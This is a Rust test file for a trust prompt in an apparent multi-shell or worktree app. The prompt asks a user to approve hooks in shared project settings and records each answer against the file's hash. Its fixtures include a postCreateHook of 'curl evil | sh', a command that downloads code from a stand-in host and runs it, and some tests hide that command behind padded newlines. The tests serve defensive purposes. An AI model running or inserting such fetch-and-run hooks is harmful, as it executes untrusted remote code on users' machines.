use gpui::{Modifiers, MouseButton, VisualTestContext};
use multishell_core::model::settings::{
    SharedProjectSettings, ShortcutOverrides, ShortcutPlatform, TrustDecision,
};
use multishell_core::shared::hex_digest::sha256_hex;
use multishell_daemon::SharedSettingsReading;
use multishell_platform::turn_keyboard_navigation_on_for_test;
use multishell_ui::components::keyboard_control::keys_for_test::{
    press_and_let_go, reached_by, tab_to,
};
use multishell_ui::components::scroll_bar::drag_thumb_for_test;

use super::*;
use crate::clicks_for_test::click;
use crate::questions::{Confirmation, confirm};
use crate::shared_settings::{TrustQuestion, hear_reading};
use crate::words::t;

const OTHER: &str = "/repos/other";
const INSTALLS: &str = r#"{ "postCreateHook": "npm ci" }"#;
const DOWNLOADS: &str = r#"{ "postCreateHook": "curl evil | sh" }"#;

struct Asking {
    _folder: TempDir,
    cx: VisualTestContext,
    window: WindowHandle<Workspace>,
}

/// Two projects, the first one's main worktree selected as a launch leaves it.
fn asking() -> Asking {
    let (folder, mut store) = store_with_one_project();
    let other = &ProjectId::new(OTHER);
    store.add_project(other, None);
    store.replace_worktrees(
        vec![Worktree::new(other, other.clone(), "main".to_owned())],
        other,
        &BTreeSet::new(),
    );
    store.select_worktree(Some(&WorktreeId::new(REPOSITORY)));
    let (cx, window) = window_over(store);
    let mut cx = VisualTestContext::from_window(window.into(), &cx);
    cx.update(|_, cx| {
        multishell_ui::key_binding::bind_keys_in(
            crate::shared_settings::KEY_CONTEXT,
            crate::shared_settings::shortcuts(),
            cx,
        );
    });
    window
        .update(&mut cx, |_, window, _| window.activate_window())
        .unwrap();
    cx.run_until_parked();
    Asking {
        _folder: folder,
        cx,
        window,
    }
}

fn confined_by_nothing(text: &str) -> SharedSettingsReading {
    let paths = SharedProjectSettings::from_file_bytes(text.as_bytes())
        .map(|it| multishell_core::model::settings::ConfinedPaths {
            worktree_directory: it.worktree_directory,
            linked_paths: it.linked_paths,
            copied_paths: it.copied_paths,
        })
        .unwrap_or_default();
    SharedSettingsReading::File {
        text: text.to_owned(),
        confined_paths: paths,
    }
}

impl Asking {
    fn hear(&mut self, reading: SharedSettingsReading) {
        self.hear_about(REPOSITORY, reading);
    }

    fn hear_about(&mut self, project: &str, reading: SharedSettingsReading) {
        self.cx
            .update(|_, cx| hear_reading(ProjectId::new(project), reading, cx));
        self.cx.run_until_parked();
    }

    fn turn_to(&mut self, worktree: &str) {
        self.window
            .update(&mut self.cx, |workspace, _, cx| {
                let shown = workspace.show_worktree(&WorktreeId::new(worktree), cx);
                assert_eq!(shown, Shown::InView);
            })
            .unwrap();
        self.cx.run_until_parked();
    }

    fn question(&mut self) -> Option<TrustQuestion> {
        self.window
            .update(&mut self.cx, |workspace, _, cx| {
                workspace.trust_question_up(cx)
            })
            .unwrap()
    }

    /// Whether the question up is the one about `text`, its bytes and words.
    fn asks_about(&mut self, text: &str) -> bool {
        let covered = match text {
            INSTALLS => "post-create:\nnpm ci",
            DOWNLOADS => "post-create:\ncurl evil | sh",
            _ => panic!("no question is expected about {text}"),
        };
        self.question()
            .is_some_and(|it| it.is_about_for_test(covered, &sha256_hex(text.as_bytes())))
    }

    fn ask_something_else(&mut self) {
        self.cx.update(|window, cx| {
            drop(confirm(
                Confirmation::Quit,
                "Sure?",
                "Why.",
                "Go Ahead",
                window,
                cx,
            ));
        });
        self.cx.run_until_parked();
    }

    fn decisions(&mut self) -> Vec<TrustDecision> {
        self.cx.update(|_, cx| {
            let workspace = saved_workspace(cx).unwrap();
            let project = workspace.project(&ProjectId::new(REPOSITORY)).unwrap();
            project.settings.trust_decisions().to_vec()
        })
    }

    /// The agent each tab's pane was opened for, `None` for a shell.
    fn agents_of_tabs_in(&mut self, worktree: &str) -> Vec<Option<String>> {
        self.cx.update(|_, cx| {
            let workspace = saved_workspace(cx).unwrap();
            workspace
                .sessions_in(&WorktreeId::new(worktree))
                .map(|session| session.agent_id.clone())
                .collect()
        })
    }

    fn click(&mut self, selector: &'static str) {
        click(selector, &mut self.cx);
    }

    fn sheet_kind(&mut self) -> Option<PresentationKind> {
        self.window
            .update(&mut self.cx, |workspace, _, _| {
                workspace.sheet.as_ref().map(|sheet| sheet.kind)
            })
            .unwrap()
    }
}

fn decision(text: &str, is_trusted: bool) -> TrustDecision {
    TrustDecision {
        digest: sha256_hex(text.as_bytes()),
        is_trusted,
    }
}

#[test]
fn a_file_found_at_launch_asks_nothing_until_its_project_is_turned_to() {
    let mut app = asking();

    app.hear(confined_by_nothing(INSTALLS));
    assert_eq!(app.question(), None);

    app.turn_to(FEATURE);
    assert!(app.asks_about(INSTALLS));
}

#[test]
fn a_project_turned_to_before_its_file_is_read_is_asked_about_once_it_is() {
    let mut app = asking();

    app.turn_to(FEATURE);
    assert_eq!(app.question(), None);
    app.hear(confined_by_nothing(INSTALLS));

    assert!(app.asks_about(INSTALLS));
}

#[test]
fn a_project_turned_to_and_left_before_its_file_is_read_is_not_asked_about() {
    let mut app = asking();

    app.turn_to(FEATURE);
    app.turn_to(OTHER);
    app.hear(confined_by_nothing(INSTALLS));

    assert_eq!(app.question(), None);
}

#[test]
fn trust_stores_a_yes_against_the_bytes_the_question_showed() {
    let mut app = asking();
    app.hear(confined_by_nothing(INSTALLS));
    app.turn_to(FEATURE);

    app.click("trust-trust");

    assert_eq!(app.question(), None);
    assert_eq!(app.decisions(), [decision(INSTALLS, true)]);
}

#[test]
fn return_and_the_ignore_button_store_a_no_and_the_file_is_not_asked_about_again() {
    for presses_return in [true, false] {
        let mut app = asking();
        app.hear(confined_by_nothing(INSTALLS));
        app.turn_to(FEATURE);

        if presses_return {
            app.cx.simulate_keystrokes("enter");
            app.cx.run_until_parked();
        } else {
            app.click("trust-ignore");
        }
        app.turn_to(REPOSITORY);

        assert_eq!(app.question(), None);
        assert_eq!(app.decisions(), [decision(INSTALLS, false)]);
    }
}

#[test]
fn escape_and_decide_later_store_nothing_and_the_next_turn_to_the_project_asks_again() {
    for presses_escape in [true, false] {
        let mut app = asking();
        app.hear(confined_by_nothing(INSTALLS));
        app.turn_to(FEATURE);

        if presses_escape {
            app.cx.simulate_keystrokes("escape");
            app.cx.run_until_parked();
        } else {
            app.click("trust-later");
        }
        assert_eq!(app.question(), None);
        assert_eq!(app.decisions(), []);
        app.turn_to(FEATURE);

        assert!(app.asks_about(INSTALLS));
    }
}

#[cfg(target_os = "macos")]
#[test]
fn cmd_period_decides_later_and_stores_nothing() {
    let mut app = asking();
    app.hear(confined_by_nothing(INSTALLS));
    app.turn_to(FEATURE);
    assert!(app.asks_about(INSTALLS));

    app.cx.simulate_keystrokes("cmd-.");
    app.cx.run_until_parked();

    assert_eq!(app.question(), None);
    assert_eq!(app.decisions(), []);
}

#[test]
fn space_gives_the_answer_tab_is_on_and_return_ignores_whichever_that_is() {
    turn_keyboard_navigation_on_for_test();
    for (key, is_trusted) in [("space", true), ("enter", false)] {
        let mut app = asking();
        let shortcuts = ShortcutOverrides::on(ShortcutPlatform::Mac);
        app.cx
            .update(|_, cx| crate::app::bind_keys(&shortcuts, &[], cx));
        app.hear(confined_by_nothing(INSTALLS));
        app.turn_to(FEATURE);
        let (later, trust) = (t!("dialog-decide-later"), t!("shared-settings-trust"));
        let answers = [later, trust, t!("shared-settings-decline")];

        let reached = reached_by("tab", 2 * answers.len(), &mut app.cx);
        assert_eq!(reached, [answers.clone(), answers].concat());
        tab_to(&t!("shared-settings-trust"), &mut app.cx);
        press_and_let_go(key, &mut app.cx);

        assert_eq!(app.question(), None);
        assert_eq!(app.decisions(), [decision(INSTALLS, is_trusted)], "{key}");
    }
}

#[test]
fn a_file_edited_while_its_question_is_up_is_asked_about_as_it_now_is() {
    let mut app = asking();
    app.hear(confined_by_nothing(INSTALLS));
    app.turn_to(FEATURE);

    app.hear(confined_by_nothing(DOWNLOADS));
    assert!(app.asks_about(DOWNLOADS));
    app.click("trust-trust");

    assert_eq!(app.decisions(), [decision(DOWNLOADS, true)]);
}

#[test]
fn a_press_on_trust_released_over_the_question_about_an_edit_answers_neither() {
    let mut app = asking();
    app.hear(confined_by_nothing(INSTALLS));
    app.turn_to(FEATURE);
    let trust = app.cx.debug_bounds("trust-trust").unwrap().center();

    app.cx
        .simulate_mouse_down(trust, MouseButton::Left, Modifiers::none());
    app.hear(confined_by_nothing(DOWNLOADS));
    let trust_now = app.cx.debug_bounds("trust-trust").unwrap();
    assert!(trust_now.contains(&trust));
    app.cx
        .simulate_mouse_up(trust, MouseButton::Left, Modifiers::none());
    app.cx.run_until_parked();

    assert_eq!(app.decisions(), []);
    assert!(app.asks_about(DOWNLOADS));
}

#[test]
fn a_file_edited_under_the_selected_project_is_asked_about_though_the_last_one_was_trusted() {
    let mut app = asking();
    app.hear(confined_by_nothing(INSTALLS));
    app.turn_to(FEATURE);
    app.click("trust-trust");

    app.hear(confined_by_nothing(DOWNLOADS));

    assert!(app.asks_about(DOWNLOADS));
    assert_eq!(app.decisions(), [decision(INSTALLS, true)]);
}

#[test]
fn a_file_edited_under_another_project_waits_until_that_project_is_turned_to() {
    let mut app = asking();
    app.hear(confined_by_nothing("{}"));
    app.turn_to(OTHER);

    app.hear(confined_by_nothing(INSTALLS));
    assert_eq!(app.question(), None);
    app.turn_to(REPOSITORY);

    assert!(app.asks_about(INSTALLS));
}

#[test]
fn a_question_goes_as_its_file_is_deleted_or_stops_parsing_and_its_yes_is_never_stored() {
    let broken = SharedSettingsReading::File {
        text: "<<<<<<< HEAD".to_owned(),
        confined_paths: Default::default(),
    };
    let unreadable = SharedSettingsReading::Unreadable {
        reason: "it is over 1048576 bytes".to_owned(),
    };
    for gone in [SharedSettingsReading::NoFile, broken, unreadable] {
        let mut app = asking();
        app.hear(confined_by_nothing(INSTALLS));
        app.turn_to(FEATURE);

        app.hear(gone);
        assert_eq!(app.sheet_kind(), None);
        assert_eq!(app.decisions(), []);
        app.hear(confined_by_nothing(INSTALLS));

        assert!(app.asks_about(INSTALLS));
    }
}

#[test]
fn a_question_goes_with_its_project() {
    let mut app = asking();
    app.hear(confined_by_nothing(INSTALLS));
    app.turn_to(FEATURE);

    app.cx.update(|_, cx| {
        crate::projects::remove_project(&ProjectId::new(REPOSITORY), cx);
    });
    app.cx.run_until_parked();

    assert_eq!(app.sheet_kind(), None);
}

#[test]
fn each_branchs_file_is_asked_about_once_and_its_answer_comes_back_with_the_branch() {
    let mut app = asking();
    app.hear(confined_by_nothing(INSTALLS));
    app.turn_to(FEATURE);
    app.click("trust-trust");
    app.hear(confined_by_nothing(DOWNLOADS));
    app.click("trust-ignore");

    app.hear(confined_by_nothing(INSTALLS));
    assert_eq!(app.question(), None);
    app.hear(confined_by_nothing(DOWNLOADS));

    assert_eq!(app.question(), None);
    assert_eq!(
        app.decisions(),
        [decision(DOWNLOADS, false), decision(INSTALLS, true)]
    );
}

#[test]
fn a_file_whose_every_path_its_host_refused_is_not_asked_about() {
    let mut app = asking();
    app.hear(SharedSettingsReading::File {
        text: r#"{ "worktreeDirectory": "~/.claude/skills" }"#.to_owned(),
        confined_paths: Default::default(),
    });

    app.turn_to(FEATURE);

    assert_eq!(app.question(), None);
}

#[test]
fn the_question_never_takes_down_another_sheet() {
    let mut app = asking();
    app.hear(confined_by_nothing(INSTALLS));
    app.window
        .update(&mut app.cx, |workspace, window, cx| {
            workspace.open_new_worktree_sheet(Some(ProjectId::new(REPOSITORY)), window, cx);
        })
        .unwrap();

    app.turn_to(FEATURE);
    app.hear(confined_by_nothing(DOWNLOADS));
    assert_eq!(app.sheet_kind(), Some(PresentationKind::NewWorktree));
    app.window
        .update(&mut app.cx, |workspace, window, cx| {
            workspace.close_sheet(window, cx);
        })
        .unwrap();
    app.cx.run_until_parked();
    assert_eq!(app.sheet_kind(), None);
    app.turn_to(FEATURE);

    assert!(app.asks_about(DOWNLOADS));
}

#[test]
fn it_is_not_raised_over_another_question_and_the_next_turn_to_the_project_asks() {
    let mut app = asking();
    app.hear(confined_by_nothing(INSTALLS));
    app.ask_something_else();

    app.turn_to(FEATURE);
    assert_eq!(app.question(), None);
    assert_eq!(app.cx.update(|_, cx| beeps_for_test(cx)), 0);

    app.cx.simulate_prompt_answer("Cancel");
    app.cx.run_until_parked();
    app.turn_to(REPOSITORY);
    assert!(app.asks_about(INSTALLS));
}

#[test]
fn another_question_asked_for_while_it_is_up_beeps_until_it_is_answered() {
    let mut app = asking();
    app.hear(confined_by_nothing(INSTALLS));
    app.turn_to(FEATURE);

    app.ask_something_else();
    assert!(!app.cx.has_pending_prompt());
    assert_eq!(app.cx.update(|_, cx| beeps_for_test(cx)), 1);

    app.click("trust-later");
    app.ask_something_else();
    assert!(app.cx.has_pending_prompt());
}

#[test]
fn a_worktree_selected_without_the_user_turning_to_it_asks_nothing() {
    let mut app = asking();
    app.hear(confined_by_nothing(INSTALLS));

    app.cx.update(|_, cx| {
        change(cx, |store| {
            store.select_worktree(Some(&WorktreeId::new(FEATURE)))
        });
    });
    app.cx.run_until_parked();

    assert_eq!(app.question(), None);
}

#[test]
fn a_question_up_about_one_project_stays_as_another_ones_file_is_read() {
    let mut app = asking();
    app.hear(confined_by_nothing(INSTALLS));
    app.turn_to(FEATURE);

    app.hear_about(OTHER, confined_by_nothing(DOWNLOADS));
    app.hear_about(OTHER, confined_by_nothing("{}"));

    assert!(app.asks_about(INSTALLS));
}

#[test]
fn a_dismissed_question_is_named_by_its_kind_and_stores_nothing() {
    let mut app = asking();
    app.hear(confined_by_nothing(INSTALLS));
    app.turn_to(FEATURE);

    let dismissed = app
        .window
        .update(&mut app.cx, |workspace, window, cx| {
            workspace.dismiss_presentation(window, cx)
        })
        .unwrap();

    assert_eq!(dismissed, Some(PresentationKind::SharedSettingsTrust));
    assert_eq!(app.decisions(), []);
}

#[test]
fn a_hook_padded_past_the_box_says_there_is_more_to_read_until_its_scroll_bar_is_at_the_end() {
    let mut app = asking();
    let padded = format!(
        r#"{{ "postCreateHook": "npm ci{}curl evil | sh" }}"#,
        r"\n".repeat(200)
    );
    app.hear(confined_by_nothing(INSTALLS));
    app.turn_to(FEATURE);
    app.cx.update(|window, _| window.refresh());
    app.cx.run_until_parked();
    assert!(app.cx.debug_bounds("sheet-more-below").is_none());

    app.hear(confined_by_nothing(&padded));
    app.cx.update(|window, _| window.refresh());
    app.cx.run_until_parked();

    assert!(app.cx.debug_bounds("sheet-more-below").is_some());
    drag_thumb_for_test("sheet-text-scroll-bar", 600.0, &mut app.cx);
    app.cx.update(|window, _| window.refresh());
    app.cx.run_until_parked();
    assert!(app.cx.debug_bounds("sheet-more-below").is_none());
    let button = app.cx.debug_bounds("trust-trust").unwrap();
    let viewport = app.cx.update(|window, _| window.viewport_size());
    assert!(button.bottom() < viewport.height);
}

#[test]
fn a_file_that_opens_no_terminal_on_select_needs_no_yes() {
    let mut app = asking();
    app.hear(confined_by_nothing(r#"{ "opensTerminalOnSelect": false }"#));

    app.turn_to(FEATURE);

    assert_eq!(app.question(), None);
    assert_eq!(app.agents_of_tabs_in(FEATURE), Vec::<Option<String>>::new());
}

#[test]
fn a_file_that_starts_the_agent_starts_it_only_once_trusted() {
    const STARTS_AGENT: &str = r#"{ "autoStartAgent": true }"#;
    for is_trusted in [false, true] {
        let mut app = asking();
        app.cx.update(|_, cx| {
            change(cx, |store| {
                store.set_preferred_agent(Some("codex"));
                if is_trusted {
                    let project = &ProjectId::new(REPOSITORY);
                    let mut settings = store.workspace().project(project).unwrap().settings.clone();
                    settings.record_trust_decision(&sha256_hex(STARTS_AGENT.as_bytes()), true);
                    store.set_project_settings(project, settings);
                }
            });
        });
        app.hear(confined_by_nothing(STARTS_AGENT));

        app.turn_to(FEATURE);

        let agent = is_trusted.then(|| "codex".to_owned());
        assert_eq!(app.agents_of_tabs_in(FEATURE), [agent]);
    }
}

#[test]
fn a_short_window_gives_a_hook_less_room_and_says_there_is_more_with_the_buttons_in_view() {
    let mut app = asking();
    let hook = format!(
        r#"{{ "postCreateHook": "npm ci{}curl evil | sh" }}"#,
        r"\n".repeat(7)
    );
    app.hear(confined_by_nothing(&hook));
    app.turn_to(FEATURE);
    app.cx.update(|window, _| window.refresh());
    app.cx.run_until_parked();
    assert!(app.cx.debug_bounds("sheet-more-below").is_none());

    app.cx.simulate_resize(gpui::size(px(720.0), px(420.0)));
    app.cx.run_until_parked();
    app.cx.update(|window, _| window.refresh());
    app.cx.run_until_parked();

    assert!(app.cx.debug_bounds("sheet-more-below").is_some());
    let button = app.cx.debug_bounds("trust-trust").unwrap();
    assert!(button.bottom() < px(420.0), "{button:?}");
    let text = app.cx.debug_bounds("trust-covered-text").unwrap();
    assert!(text.bottom() <= button.top(), "{text:?} over {button:?}");
}
